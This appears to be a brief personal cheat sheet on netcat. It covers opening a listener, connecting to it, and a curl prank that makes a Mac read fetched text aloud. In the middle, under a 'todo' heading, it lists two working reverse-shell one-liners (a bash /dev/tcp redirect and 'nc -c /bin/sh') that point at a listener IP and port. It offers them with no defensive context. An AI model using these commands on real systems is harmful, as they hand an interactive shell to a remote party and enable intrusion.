
### Listen for incoming connections
Create a server and specify port number
`netcat -l -p [port]`

### Connect to listener
`netcat [server-ip-address] [port]`


## todo make sense of the following:
`bash -i >& /dev/tcp/192.168.100.99/1337 0>&1`

`nc -c /bin/sh 192.168.100.99 1337`


### Especially fun if you want to fuck with your friends with macs
`curl -s https://baconipsum.com/api/?type=all-meat |say`